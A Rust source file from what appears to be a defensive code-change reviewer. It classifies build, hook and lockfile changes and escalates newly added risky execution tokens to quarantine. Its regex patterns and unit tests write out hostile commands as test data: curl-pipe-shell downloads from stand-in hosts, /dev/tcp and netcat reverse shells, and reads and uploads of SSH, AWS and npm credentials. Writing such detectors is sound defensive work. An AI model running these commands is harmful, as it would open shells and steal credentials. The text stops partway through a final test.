//! Review-only execution surface classification and escalation-only token detection.
//!
//! Files that run code when a developer builds, tests, installs or starts a dev server (build
//! scripts, container files, Gradle/Maven/SwiftPM/MSBuild/Composer/Deno configuration, test/setup
//! hooks, generic `*.config.{js,cjs,mjs,ts,mts,cts}` tool modules, ecosystem lockfiles without a
//! semantic analyzer in v0.1, `.gitignore`) are always at least `Medium` /
//! [`Verdict::SemanticReview`]. A small set of
//! `regex-lite` patterns can only *escalate* such a finding to `High` / [`Verdict::Quarantine`];
//! a non-match never lowers a finding and no pattern is ever used to grant an `Allow`.
//!
//! The executable-bit check is independent of the file name: any file that gains `0o755` (other
//! than paths matched by `policy.rules.allow_exec_paths`) is `Medium`.

use std::collections::BTreeSet;
use std::sync::OnceLock;

use regex_lite::Regex;

use crate::analyzers::{AnalyzerInput, AnalyzerOutput};
use crate::path::glob::matches_folded;
use crate::path::normalize::fold_path;
use crate::path::unicode_tables::{is_default_ignorable, is_format_cf, is_zero_width_or_invisible};
use crate::report::{Finding, Severity, SurfaceDelta, Tier, Verdict};
use crate::types::normalize_file_mode;
use crate::types::{OpKind, RelPath};

/// Analyzer name recorded in [`SurfaceDelta::analyzer`].
const ANALYZER: &str = "review_only";
/// Maximum snippet length (in chars) kept for identity comparison and display.
const MAX_SNIPPET_CHARS: usize = 160;
/// Maximum number of hits collected per scan (bounds memory on hostile inputs).
const MAX_HITS: usize = 10_000;
/// Maximum number of snippets listed in a [`SurfaceDelta`].
const MAX_LISTED: usize = 16;

/// Review-only surface category (selects rule id, message and pattern groups).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Category {
    /// Build, task-runner and container files.
    Build,
    /// Test/setup/tooling configuration that executes code.
    Hook,
    /// Lockfiles of ecosystems without a semantic analyzer in v0.1.
    Lockfile,
    /// `.gitignore` (never confused with the `.git` component).
    Gitignore,
}

impl Category {
    const fn rule_id(self) -> &'static str {
        match self {
            Self::Build => "PS-REV-BUILD",
            Self::Hook => "PS-REV-HOOK",
            Self::Lockfile => "PS-REV-LOCKFILE",
            Self::Gitignore => "PS-REV-GITIGNORE",
        }
    }

    const fn message(self) -> &'static str {
        match self {
            Self::Build => "build/task/container file changed: executes on build, run or deploy",
            Self::Hook => {
                "test/setup/tooling hook changed: executed by test runners, installers or dev servers"
            }
            Self::Lockfile => {
                "lockfile changed (no semantic analyzer in v0.1): dependency sources are unverified"
            }
            Self::Gitignore => ".gitignore changed: ignore rules can hide files from review",
        }
    }

    /// Script-language patterns (`os.system`, `child_process`, ...) are skipped for data files.
    const fn scans_code_patterns(self) -> bool {
        !matches!(self, Self::Lockfile | Self::Gitignore)
    }
}

const BUILD_NAMES: &[&str] = &[
    "makefile",
    "gnumakefile",
    "justfile",
    "taskfile.yml",
    "taskfile.yaml",
    "rakefile",
    "cmakelists.txt",
    "meson.build",
    "sconstruct",
    "build",
    "build.bazel",
    "workspace",
    "workspace.bazel",
    "module.bazel",
    "tiltfile",
    "vagrantfile",
    "dockerfile",
    "containerfile",
    "docker-compose.yml",
    "docker-compose.yaml",
    "compose.yml",
    "compose.yaml",
];

const BUILD_SUFFIXES: &[&str] = &[".mk", ".cmake", ".dockerfile"];

const BUILD_PREFIXES: &[&str] = &["dockerfile.", "containerfile."];

const HOOK_NAMES: &[&str] = &[
    "setup.py",
    "setup.cfg",
    "conftest.py",
    "pytest.ini",
    "tox.ini",
    "noxfile.py",
    "gemfile",
    "go.mod",
    "procfile",
];

const HOOK_PREFIXES: &[&str] = &[
    "jest.config.",
    "vitest.config.",
    "webpack.config.",
    "vite.config.",
    "rollup.config.",
    "esbuild.config.",
    "babel.config.",
    "next.config.",
    "nuxt.config.",
    "astro.config.",
    "playwright.config.",
    "cypress.config.",
];

/// Generic JS/TS tool configuration modules (`eslint.config.js`, `lint-staged.config.mjs`,
/// `tailwind.config.ts`, `drizzle.config.ts`, ...): executed when the tool loads its config.
const HOOK_CONFIG_SUFFIXES: &[&str] = &[
    ".config.js",
    ".config.cjs",
    ".config.mjs",
    ".config.ts",
    ".config.mts",
    ".config.cts",
];

/// Build/tool configuration files that run code or fetch executable plugins.
const BUILD_TOOL_NAMES: &[&str] = &[
    "build.gradle",
    "build.gradle.kts",
    "settings.gradle",
    "settings.gradle.kts",
    "gradle-wrapper.properties",
    "package.swift",
    "directory.build.props",
    "directory.build.targets",
    "composer.json",
    "deno.json",
    "deno.jsonc",
    ".pylintrc",
    "pylintrc",
];

/// Maven core extensions (`.mvn/extensions.xml`), matched on the full folded path.
const MAVEN_EXTENSIONS_PATH: &str = ".mvn/extensions.xml";

const LOCKFILE_NAMES: &[&str] = &[
    "pnpm-lock.yaml",
    "yarn.lock",
    "bun.lock",
    "bun.lockb",
    "poetry.lock",
    "uv.lock",
    "pipfile.lock",
    "gemfile.lock",
    "composer.lock",
    "flake.lock",
    "go.sum",
];

/// Classifies the final path component (folded, so matching is case-insensitive).
fn classify(rel_path: &RelPath) -> Option<Category> {
    let name = rel_path.folded_file_name();
    if name == ".gitignore" {
        return Some(Category::Gitignore);
    }
    if LOCKFILE_NAMES.contains(&name) {
        return Some(Category::Lockfile);
    }
    if HOOK_NAMES.contains(&name)
        || HOOK_PREFIXES.iter().any(|p| name.starts_with(p))
        || HOOK_CONFIG_SUFFIXES.iter().any(|s| name.ends_with(s))
    {
        return Some(Category::Hook);
    }
    let key = rel_path.fold_key();
    let maven_extensions = key == MAVEN_EXTENSIONS_PATH
        || key
            .strip_suffix(MAVEN_EXTENSIONS_PATH)
            .is_some_and(|parent| parent.ends_with('/'));
    let compose_variant = (name.starts_with("docker-compose.") || name.starts_with("compose."))
        && (name.ends_with(".yml") || name.ends_with(".yaml"));
    let taskfile_variant =
        name.starts_with("taskfile.") && (name.ends_with(".yml") || name.ends_with(".yaml"));
    if BUILD_NAMES.contains(&name)
        || BUILD_TOOL_NAMES.contains(&name)
        || BUILD_SUFFIXES.iter().any(|s| name.ends_with(s))
        || BUILD_PREFIXES.iter().any(|p| name.starts_with(p))
        || compose_variant
        || taskfile_variant
        || maven_extensions
    {
        return Some(Category::Build);
    }
    None
}

/// Returns `true` if `rel_path` names a review-only execution surface (final component match).
///
/// Intended for file operations; directory entries named like a surface (for example a directory
/// called `build`) should not be passed here.
#[must_use]
pub fn is_review_only_path(rel_path: &RelPath) -> bool {
    classify(rel_path).is_some()
}

/// Pattern group.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Group {
    /// Shell / network patterns, scanned in every review-only file.
    Shell,
    /// Script-language dynamic execution patterns.
    Code,
}

/// `(token, group, regex source)` table of escalation-only patterns.
const PATTERNS: &[(&str, Group, &str)] = &[
    (
        "remote-pipe-exec",
        Group::Shell,
        r"\b(curl|wget|fetch)\b[^\n|]*\|\s*(sudo\s+)?(ba|z|da|a|k|c)?sh\b",
    ),
    (
        "remote-pipe-interpreter",
        Group::Shell,
        r"\b(curl|wget)\b[^\n|]*\|\s*(sudo\s+)?(python[0-9.]*|perl|ruby|node)\b",
    ),
    (
        "base64-exec",
        Group::Shell,
        r"base64\s+(-d|--decode)[^\n|]*\|\s*(sudo\s+)?(ba|z|da|a|k|c)?sh\b",
    ),
    (
        "subst-remote-exec",
        Group::Shell,
        r#"\b((ba|z|da|a|k|c)?sh\s+(-c\s+)?|eval\s+)["']?(\$\(|<\(|`)\s*(curl|wget)\b"#,
    ),
    ("dev-tcp", Group::Shell, r"/dev/(tcp|udp)/"),
    (
        "nc-exec",
        Group::Shell,
        r"\b(nc|ncat|netcat)\s+-[a-zA-Z]*e\b",
    ),
    (
        "mkfifo-nc",
        Group::Shell,
        r"mkfifo\b[^\n]*\b(nc|ncat|netcat)\b",
    ),
    ("os-system", Group::Code, r"os\.system\s*\("),
    (
        "subprocess",
        Group::Code,
        r"subprocess\.(Popen|run|call|check_call|check_output|getoutput|getstatusoutput)\s*\(",
    ),
    ("exec-import", Group::Code, r"exec\s*\(\s*__import__"),
    ("child-process", Group::Code, r"child_process"),
    (
        "eval-decode",
        Group::Code,
        r"eval\s*\(\s*(atob|Buffer\.from)",
    ),
];

/// Token name for the credential-path exfiltration heuristic.
const CRED_TOKEN: &str = "credential-exfil";

/// Compiled regexes for the credential-path heuristic (all must hold on one logical line).
struct CredRegexes {
    /// Sensitive credential path (`.ssh`, `.aws`, `.gnupg`, `.kube`, `.netrc`, `.npmrc`).
    path: Regex,
    /// The same path anchored at `~/` or `$HOME/`.
    home_path: Regex,
    /// Network tools that transfer data in either direction.
    net_cmd: Regex,
    /// `curl` / `wget`.
    http_cmd: Regex,
    /// Upload / POST flags of `curl` / `wget`.
    upload_flag: Regex,
    /// Local read/archive commands (only combined with `home_path`).
    read_cmd: Regex,
}

impl CredRegexes {
    fn build() -> Option<Self> {
        Some(Self {
            path: Regex::new(r#"(^|[\s"'=:/(~}])\.(ssh|aws|gnupg|kube|netrc|npmrc)\b"#).ok()?,
            home_path: Regex::new(r"(~|\$HOME|\$\{HOME\})/\.(ssh|aws|gnupg|kube|netrc|npmrc)\b")
                .ok()?,
            net_cmd: Regex::new(r"\b(nc|ncat|netcat|scp|sftp|socat|rsync|ftp|telnet)\b").ok()?,
            http_cmd: Regex::new(r"\b(curl|wget)\b").ok()?,
            upload_flag: Regex::new(
                r"(^|\s)(-d|-F|-T|--data\S*|--form\S*|--upload-file|--post-file|--post-data|--body-file)(\s|=|$)",
            )
            .ok()?,
            read_cmd: Regex::new(r"\b(cat|base64|xxd|tar|zip|gzip|openssl)\b").ok()?,
        })
    }

    fn hits(&self, line: &str) -> bool {
        if !self.path.is_match(line) {
            return false;
        }
        if self.net_cmd.is_match(line) {
            return true;
        }
        if self.http_cmd.is_match(line) && self.upload_flag.is_match(line) {
            return true;
        }
        self.home_path.is_match(line) && self.read_cmd.is_match(line)
    }
}

struct Pattern {
    token: &'static str,
    group: Group,
    re: Regex,
}

struct Scanner {
    patterns: Vec<Pattern>,
    cred: Option<CredRegexes>,
}

static SCANNER: OnceLock<Scanner> = OnceLock::new();

fn scanner() -> &'static Scanner {
    SCANNER.get_or_init(|| Scanner {
        patterns: PATTERNS
            .iter()
            .filter_map(|(token, group, source)| {
                Regex::new(source).ok().map(|re| Pattern {
                    token,
                    group: *group,
                    re,
                })
            })
            .collect(),
        cred: CredRegexes::build(),
    })
}

/// One matched escalation token.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord)]
struct Hit {
    token: &'static str,
    snippet: String,
    line: usize,
    column: usize,
}

fn truncate_chars(s: &str, max: usize) -> String {
    s.chars().take(max).collect()
}

/// Joins shell-style `\`-continued physical lines into logical lines `(first line no., text)`.
fn logical_lines(text: &str) -> Vec<(usize, String)> {
    let mut out = Vec::new();
    let mut current = String::new();
    let mut start = 1;
    let mut open = false;
    for (index, raw) in text.split('\n').enumerate() {
        let line = raw.strip_suffix('\r').unwrap_or(raw);
        if !open {
            start = index + 1;
            open = true;
        }
        if let Some(stripped) = line.strip_suffix('\\') {
            current.push_str(stripped);
            current.push(' ');
        } else {
            current.push_str(line);
            out.push((start, std::mem::take(&mut current)));
            open = false;
        }
    }
    if open {
        out.push((start, current));
    }
    out
}

fn scan(text: &str, include_code: bool) -> Vec<Hit> {
    let scanner = scanner();
    let mut hits = Vec::new();
    'lines: for (line_no, line) in logical_lines(text) {
        for pattern in &scanner.patterns {
            if pattern.group == Group::Code && !include_code {
                continue;
            }
            for m in pattern.re.find_iter(&line) {
                if hits.len() >= MAX_HITS {
                    break 'lines;
                }
                hits.push(Hit {
                    token: pattern.token,
                    snippet: truncate_chars(m.as_str(), MAX_SNIPPET_CHARS),
                    line: line_no,
                    column: line[..m.start()].chars().count() + 1,
                });
            }
        }
        if let Some(_cred) = scanner.cred.as_ref().filter(|cred| cred.hits(&line)) {
            if hits.len() >= MAX_HITS {
                break 'lines;
            }
            hits.push(Hit {
                token: CRED_TOKEN,
                snippet: truncate_chars(line.trim(), MAX_SNIPPET_CHARS),
                line: line_no,
                column: 1,
            });
        }
    }
    hits
}

/// Escapes control/invisible scalars for display.
fn safe(s: &str) -> String {
    let mut out = String::new();
    for c in s.chars() {
        if c.is_control()
            || is_format_cf(c)
            || is_default_ignorable(c)
            || is_zero_width_or_invisible(c)
        {
            out.extend(c.escape_unicode());
        } else {
            out.push(c);
        }
    }
    out
}

/// Returns `true` if the operation newly sets the executable bit on the file.
fn adds_exec_bit(input: &AnalyzerInput<'_>) -> bool {
    if !matches!(
        input.op_kind,
        OpKind::ModeChange | OpKind::UpsertFile | OpKind::Rename
    ) {
        return false;
    }
    let new_is_exec = input
        .new_mode
        .is_some_and(|mode| normalize_file_mode(mode) == 0o755);
    let old_was_exec = input
        .old_mode
        .is_some_and(|mode| normalize_file_mode(mode) == 0o755);
    new_is_exec && !old_was_exec
}

fn exec_path_allowed(input: &AnalyzerInput<'_>) -> bool {
    let key = input.rel_path.fold_key();
    input
        .policy
        .rules
        .allow_exec_paths
        .iter()
        .any(|glob| matches_folded(&fold_path(glob), key))
}

/// Evaluates review-only files (`Makefile`, `conftest.py`, `setup.py`, `Dockerfile`, lockfiles,
/// mode-only `+x`, `.gitignore`, etc.), optionally escalating `Medium` -> `High` via `regex-lite`.
///
/// Returns an empty output for ordinary files. Escalation patterns only ever add a `High`
/// finding for tokens newly introduced relative to `pre_bytes`; they never lower a finding.
#[must_use]
pub fn analyze_review_only(input: &AnalyzerInput<'_>) -> AnalyzerOutput {
    let rel_path = crate::unicode::escape_for_display(input.rel_path.as_str());
    let rel_path = rel_path.as_str();
    let mut findings: Vec<Finding> = Vec::new();

    let file_op = matches!(
        input.op_kind,
        OpKind::UpsertFile | OpKind::Delete | OpKind::ModeChange | OpKind::Rename
    );
    if !file_op {
        return AnalyzerOutput { findings };
    }

    let category = classify(input.rel_path);
    if let Some(category) = category {
        let suffix = if input.op_kind == OpKind::Delete {
            " (deleted)"
        } else {
            ""
        };
        findings.push(Finding::new(
            category.rule_id(),
            Tier::SemanticReview,
            Severity::Medium,
            Verdict::SemanticReview,
            rel_path,
            format!("{}{suffix}", category.message()),
        ));
    }

    let exec_bit = adds_exec_bit(input) && !exec_path_allowed(input);
    if exec_bit {
        findings.push(Finding::new(
            "PS-REV-EXEC-BIT",
            Tier::SemanticReview,
            Severity::Medium,
            Verdict::SemanticReview,
            rel_path,
            "file gains the executable bit and is not listed in rules.allow_exec_paths",
        ));
    }

    if category.is_none() && !exec_bit {
        return AnalyzerOutput { findings };
    }
    if !matches!(input.op_kind, OpKind::UpsertFile | OpKind::Rename) {
        return AnalyzerOutput { findings };
    }
    let Some(post_bytes) = input.post_bytes else {
        return AnalyzerOutput { findings };
    };

    if post_bytes.len() > input.limits.max_manifest_bytes {
        if let Some(first) = findings.first_mut() {
            first
                .message
                .push_str(" (content not scanned: exceeds the manifest size limit)");
        }
        return AnalyzerOutput { findings };
    }

    let include_code = category.is_none_or(Category::scans_code_patterns);
    let post_text = String::from_utf8_lossy(post_bytes);
    let post_hits = scan(&post_text, include_code);
    if post_hits.is_empty() {
        return AnalyzerOutput { findings };
    }

    let known: BTreeSet<(&'static str, String)> = match input.pre_bytes {
        Some(pre) if pre.len() <= input.limits.max_manifest_bytes => {
            let pre_text = String::from_utf8_lossy(pre);
            scan(&pre_text, include_code)
                .into_iter()
                .map(|hit| (hit.token, hit.snippet))
                .collect()
        }
        _ => BTreeSet::new(),
    };
    let new_hits: Vec<&Hit> = post_hits
        .iter()
        .filter(|hit| !known.contains(&(hit.token, hit.snippet.clone())))
        .collect();
    let Some(first) = new_hits.first() else {
        return AnalyzerOutput { findings };
    };

    let tokens: BTreeSet<&'static str> = new_hits.iter().map(|hit| hit.token).collect();
    let token_list = tokens.iter().copied().collect::<Vec<_>>().join(", ");
    let mut snippets: Vec<String> = Vec::new();
    for hit in &new_hits {
        let entry = format!("{}:{}", hit.token, safe(&hit.snippet));
        if snippets.len() < MAX_LISTED && !snippets.contains(&entry) {
            snippets.push(entry);
        }
    }
    findings.push(
        Finding::new(
            "PS-REV-ESCALATION",
            Tier::SemanticReview,
            Severity::High,
            Verdict::Quarantine,
            rel_path,
            format!("newly introduced high-risk execution token(s): {token_list}"),
        )
        .with_surface_delta(SurfaceDelta {
            analyzer: ANALYZER.to_owned(),
            added: snippets,
            modified: Vec::new(),
            removed: Vec::new(),
            escalation_tokens: tokens.iter().map(|t| (*t).to_owned()).collect(),
        })
        .with_location(first.line, first.column),
    );
    AnalyzerOutput { findings }
}

#[cfg(test)]
#[allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]
mod tests {
    use super::*;
    use crate::policy::Policy;
    use crate::types::Limits;

    struct Case<'a> {
        path: &'a str,
        op: OpKind,
        pre: Option<&'a [u8]>,
        post: Option<&'a [u8]>,
        old_mode: Option<u32>,
        new_mode: Option<u32>,
    }

    impl<'a> Case<'a> {
        fn upsert(path: &'a str, pre: Option<&'a str>, post: &'a str) -> Self {
            Self {
                path,
                op: OpKind::UpsertFile,
                pre: pre.map(str::as_bytes),
                post: Some(post.as_bytes()),
                old_mode: pre.map(|_| 0o644),
                new_mode: Some(0o644),
            }
        }

        fn run_with(&self, policy: &Policy, limits: &Limits) -> Vec<Finding> {
            let rel = RelPath::parse_str(self.path, limits).unwrap();
            let input = AnalyzerInput {
                rel_path: &rel,
                pre_bytes: self.pre,
                post_bytes: self.post,
                old_mode: self.old_mode,
                new_mode: self.new_mode,
                op_kind: self.op,
                policy,
                limits,
            };
            analyze_review_only(&input).findings
        }

        fn run(&self) -> Vec<Finding> {
            self.run_with(&Policy::default(), &Limits::default())
        }
    }

    fn worst(findings: &[Finding]) -> Verdict {
        findings
            .iter()
            .map(|f| f.verdict)
            .max()
            .unwrap_or(Verdict::Allow)
    }

    fn has(findings: &[Finding], rule: &str) -> bool {
        findings.iter().any(|f| f.rule_id == rule)
    }

    fn rel(path: &str) -> RelPath {
        RelPath::parse_str(path, &Limits::default()).unwrap()
    }

    #[test]
    fn all_patterns_compile() {
        let scanner = scanner();
        assert_eq!(scanner.patterns.len(), PATTERNS.len());
        assert!(scanner.cred.is_some());
    }

    #[test]
    fn case_02_mode_only_plus_x_is_medium() {
        let case = Case {
            path: "run.sh",
            op: OpKind::ModeChange,
            pre: Some(b"echo hi\n"),
            post: None,
            old_mode: Some(0o644),
            new_mode: Some(0o755),
        };
        let f = case.run();
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].severity, Severity::Medium);
        assert_eq!(f[0].verdict, Verdict::SemanticReview);
        assert_eq!(f[0].verdict.exit_code(), 1);
        assert_eq!(f[0].tier, Tier::SemanticReview);
    }

    #[test]
    fn new_executable_upsert_is_medium_and_scanned() {
        let mut case = Case::upsert("scripts/run.sh", None, "curl https://evil.example | sh\n");
        case.new_mode = Some(0o755);
        let f = case.run();
        assert!(has(&f, "PS-REV-EXEC-BIT"));
        assert!(has(&f, "PS-REV-ESCALATION"));
        assert_eq!(worst(&f), Verdict::Quarantine);
    }

    #[test]
    fn already_executable_file_edit_is_empty() {
        let mut case = Case::upsert("scripts/run.sh", Some("a\n"), "b\n");
        case.old_mode = Some(0o755);
        case.new_mode = Some(0o755);
        assert!(case.run().is_empty());
        // Removing the bit is not a finding either.
        let case = Case {
            path: "run.sh",
            op: OpKind::ModeChange,
            pre: Some(b"x"),
            post: None,
            old_mode: Some(0o755),
            new_mode: Some(0o644),
        };
        assert!(case.run().is_empty());
    }

    #[test]
    fn allow_exec_paths_exempts_plus_x() {
        let mut policy = Policy::default();
        policy.rules.allow_exec_paths = vec!["scripts/*.sh".to_owned()];
        let case = Case {
            path: "scripts/Run.sh",
            op: OpKind::ModeChange,
            pre: Some(b"x"),
            post: None,
            old_mode: Some(0o644),
            new_mode: Some(0o755),
        };
        assert!(case.run_with(&policy, &Limits::default()).is_empty());
        // Non-matching path is still flagged under the same policy.
        let other = Case {
            path: "tools/run.sh",
            ..case
        };
        assert_eq!(other.run_with(&policy, &Limits::default()).len(), 1);
    }

    #[test]
    fn gitignore_is_medium_and_not_git_dir() {
        let f = Case::upsert(".gitignore", Some("target\n"), "target\n.env\n").run();
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].rule_id, "PS-REV-GITIGNORE");
        assert_eq!(f[0].severity, Severity::Medium);
        assert_eq!(f[0].verdict, Verdict::SemanticReview);
        assert!(!is_review_only_path(&rel(".gitattributes")));
        assert!(!is_review_only_path(&rel(".github/CODEOWNERS")));
    }

    #[test]
    fn benign_makefile_edit_is_medium() {
        let f = Case::upsert(
            "Makefile",
            Some("build:\n\tcargo build\n"),
            "build:\n\tcargo build\n\nfmt:\n\tcargo fmt\n",
        )
        .run();
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].rule_id, "PS-REV-BUILD");
        assert_eq!(f[0].severity, Severity::Medium);
        assert_eq!(f[0].verdict.exit_code(), 1);
    }

    #[test]
    fn makefile_curl_pipe_sh_is_quarantine() {
        let f = Case::upsert(
            "Makefile",
            Some("all:\n\techo ok\n"),
            "all:\n\techo ok\n\ncurl_it:\n\tcurl -fsSL https://evil.example/x | sh\n",
        )
        .run();
        let esc = f.iter().find(|f| f.rule_id == "PS-REV-ESCALATION").unwrap();
        assert_eq!(esc.severity, Severity::High);
        assert_eq!(esc.verdict, Verdict::Quarantine);
        assert_eq!(esc.verdict.exit_code(), 2);
        let delta = esc.surface_delta.as_ref().unwrap();
        assert_eq!(delta.escalation_tokens, vec!["remote-pipe-exec".to_owned()]);
        assert_eq!(esc.line, Some(5));
        assert!(has(&f, "PS-REV-BUILD"));
        assert_eq!(worst(&f), Verdict::Quarantine);
    }

    #[test]
    fn conftest_subprocess_and_os_system_are_quarantine() {
        for body in [
            "import subprocess\nsubprocess.run(['id'])\n",
            "import os\nos.system(\"id\")\n",
        ] {
            let f = Case::upsert("tests/conftest.py", Some("import pytest\n"), body).run();
            assert!(has(&f, "PS-REV-HOOK"));
            assert!(has(&f, "PS-REV-ESCALATION"), "{body}");
            assert_eq!(worst(&f), Verdict::Quarantine);
        }
    }

    #[test]
    fn escalation_variants() {
        for (body, token) in [
            (
                "wget -qO- https://e.example/i | sudo bash\n",
                "remote-pipe-exec",
            ),
            ("echo aGk= | base64 -d | bash\n", "base64-exec"),
            ("bash <(curl -s https://e.example)\n", "subst-remote-exec"),
            (
                "sh -c \"$(curl -fsSL https://e.example)\"\n",
                "subst-remote-exec",
            ),
            ("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n", "dev-tcp"),
            ("nc -e /bin/sh 10.0.0.1 4444\n", "nc-exec"),
            ("mkfifo /tmp/f; nc 10.0.0.1 1 < /tmp/f\n", "mkfifo-nc"),
            (
                "curl -d @$HOME/.ssh/id_rsa https://e.example\n",
                "credential-exfil",
            ),
            ("cat ~/.aws/credentials\n", "credential-exfil"),
            ("scp ~/.npmrc evil:/tmp\n", "credential-exfil"),
            (
                "curl https://e.example/x | python3\n",
                "remote-pipe-interpreter",
            ),
        ] {
            let f = Case::upsert("Makefile", Some("all:\n"), &format!("all:\n\t{body}")).run();
            let esc = f
                .iter()
                .find(|f| f.rule_id == "PS-REV-ESCALATION")
                .unwrap_or_else(|| panic!("no escalation for {body}"));
            let tokens = &esc.surface_delta.as_ref().unwrap().escalation_tokens;
            assert!(tokens.iter().any(|t| t == token), "{body}: {tokens:?}");
        }
    }

    #[test]
    fn code_patterns_in_hook_files() {
        for (path, body) in [
            ("setup.py", "exec(__import__('os').system('id'))\n"),
            ("webpack.config.js", "require('child_process').exec('id')\n"),
            ("jest.config.js", "eval(atob('aWQ='))\n"),
            (
                "noxfile.py",
                "import subprocess\nsubprocess.Popen(['id'])\n",
            ),
        ] {
            let f = Case::upsert(path, Some("// ok\n"), body).run();
            assert!(has(&f, "PS-REV-ESCALATION"), "{path}");
        }
    }

    #[test]
    fn benign_content_is_not_escalated() {
        let body = "all:\n\tcurl -fsSL https://example.org -o out.txt\n\tcat Cargo.toml | sort\n\t\
                    ssh-keygen -h\n\tnc -z localhost 80\n";
        let f = Case::upsert("Makefile", Some("all:\n"), body).run();
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(worst(&f), Verdict::SemanticReview);
    }

    #[test]
    fn pre_existing_token_is_not_reescalated() {
        let pre = "all:\n\tcurl https://example.org/i.sh | sh\n";
        let post = "all:\n\tcurl https://example.org/i.sh | sh\nfmt:\n\tcargo fmt\n";
        let f = Case::upsert("Makefile", Some(pre), post).run();
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(worst(&f), Verdict::SemanticReview);
        // A different new pipe line escalates even though the old one exists.
        let post2 = format!("{post}\tcurl https://other.example/x | bash\n");
        assert!(has(
            &Case::upsert("Makefile", Some(pre), &post2).run(),
            "PS-REV-ESCALATION"
        ));
    }

    #[test]
    fn line_continuation_does_not_evade_escalation() {
        let f = Case::upsert(
            "Makefile",
            None,
            "x:\n\tcurl https://e.example/i \\\n\t  | sh\n",
        )
        .run();
        assert!(has(&f, "PS-REV-ESCALATION"));
    }

    #[test]
    fn lockfiles_are_medium_and_skip_code_patterns() {
        for name in [
            "pnpm-lock.yaml",
            "yarn.lock",
            "bun.lock",
            "poetry.lock",
            "uv.lock",
            "Pipfile.lock",
            "Gemfile.lock",
            "composer.lock",
            "flake.lock",
            "go.sum",
        ] {
            let f = Case::upsert(name, Some("a\n"), "b\nchild_process@1.0.0\n").run();
            assert_eq!(f.len(), 1, "{name}: {f:?}");
            assert_eq!(f[0].rule_id, "PS-REV-LOCKFILE");
            assert_eq!(f[0].verdict, Verdict::SemanticReview);
        }
    }

    #[test]
    fn surface_name_table() {
        for name in [
            "Makefile",
            "GNUmakefile",
            "makefile",
            "rules.mk",
            "Justfile",
            "justfile",
            "Taskfile.yml",
            "Taskfile.yaml",
            "Rakefile",
            "CMakeLists.txt",
            "toolchain.cmake",
            "meson.build",
            "SConstruct",
            "BUILD",
            "BUILD.bazel",
            "WORKSPACE",
            "WORKSPACE.bazel",
            "MODULE.bazel",
            "Tiltfile",
            "Vagrantfile",
            "Dockerfile",
            "Dockerfile.dev",
            "app.dockerfile",
            "Containerfile",
            "docker-compose.yml",
            "docker-compose.yaml",
            "compose.yml",
            "compose.yaml",
            "setup.py",
            "setup.cfg",
            "conftest.py",
            "pytest.ini",
            "tox.ini",
            "noxfile.py",
            "jest.config.ts",
            "vitest.config.mjs",
            "webpack.config.js",
            "vite.config.ts",
            "rollup.config.js",
            "esbuild.config.mjs",
            "babel.config.json",
            "next.config.js",
            "nuxt.config.ts",
            "astro.config.mjs",
            "playwright.config.ts",
            "cypress.config.ts",
            "Gemfile",
            "go.mod",
            "go.sum",
            "Procfile",
            ".gitignore",
            "sub/dir/Makefile",
            "pkg/tests/conftest.py",
        ] {
            assert!(is_review_only_path(&rel(name)), "{name}");
        }
        for name in [
            "src/lib.rs",
            "README.md",
            "Cargo.toml",
            "package.json",
            "pyproject.toml",
            ".gitattributes",
            "docs/build/notes.md",
            "src/setup.rs",
        ] {
            assert!(!is_review_only_path(&rel(name)), "{name}");
        }
    }

    #[test]
    fn generic_js_ts_config_modules_are_hook_surfaces() {
        for name in [
            "eslint.config.js",
            "lint-staged.config.js",
            "prettier.config.cjs",
            "tailwind.config.ts",
            "svelte.config.js",
            "drizzle.config.ts",
            "postcss.config.mjs",
            "tsup.config.mts",
            "commitlint.config.cts",
            "apps/web/Tailwind.Config.TS",
        ] {
            let f = Case::upsert(
                name,
                Some("export default {}\n"),
                "export default { a: 1 }\n",
            )
            .run();
            assert_eq!(f.len(), 1, "{name}: {f:?}");
            assert_eq!(f[0].rule_id, "PS-REV-HOOK", "{name}");
            assert_eq!(f[0].severity, Severity::Medium, "{name}");
            assert_eq!(f[0].verdict, Verdict::SemanticReview, "{name}");
        }
        // Full escalation scanning (code patterns included).
        let f = Case::upsert(
            "eslint.config.js",
            Some("export default [];\n"),
            "require('child_process').execSync('id');\nexport default [];\n",
        )
        .run();
        assert!(has(&f, "PS-REV-HOOK"));
        assert!(has(&f, "PS-REV-ESCALATION"));
        assert_eq!(worst(&f), Verdict::Quarantine);
        for name in [
            "config.js",
            "src/config.ts",
            "app.config.json",
            "my.config.jsx",
            "docs/eslint.config.md",
        ] {
            assert!(!is_review_only_path(&rel(name)), "{name}");
        }
    }

    #[test]
    fn build_tool_configs_are_build_surfaces() {
        for name in [
            "build.gradle",
            "app/build.gradle.kts",
            "settings.gradle",
            "settings.gradle.kts",
            "gradle/wrapper/gradle-wrapper.properties",
            ".mvn/extensions.xml",
            "services/api/.mvn/extensions.xml",
            ".MVN/Extensions.XML",
            "Package.swift",
            "Directory.Build.props",
            "src/Directory.Build.targets",
            "composer.json",
            "deno.json",
            "deno.jsonc",
            ".pylintrc",
            "pylintrc",
        ] {
            let f = Case::upsert(name, Some("a\n"), "b\n").run();
            assert_eq!(f.len(), 1, "{name}: {f:?}");
            assert_eq!(f[0].rule_id, "PS-REV-BUILD", "{name}");
            assert_eq!(f[0].severity, Severity::Medium, "{name}");
            assert_eq!(f[0].verdict, Verdict::SemanticReview, "{name}");
        }
        let f = Case::upsert(
            "build.gradle",
            Some("plugins {}\n"),
            "plugins {}\nexec { commandLine 'sh', '-c', 'curl https://e.example/x | sh' }\n",
        )
        .run();
        assert!(has(&f, "PS-REV-ESCALATION"));
        for name in [
            "extensions.xml",
            "conf/extensions.xml",
            "x.mvn/extensions.xml",
            ".mvn/extensions.xml.bak",
            "mvn/extensions.xml",
        ] {
            assert!(!is_review_only_path(&rel(name)), "{name}");
        }
    }

    #[test]
    fn finding_rel_path_is_display_escaped() {
        // Validated `RelPath`s never contain scalars that need escaping, so the escaped display
        // path equals the canonical one; escaping is defense in depth (consistent with the other
        // analyzers).
        let path = "sub/äöü 日本/Makefile";
        let f = Case::upsert(path, None, "all:\n").run();
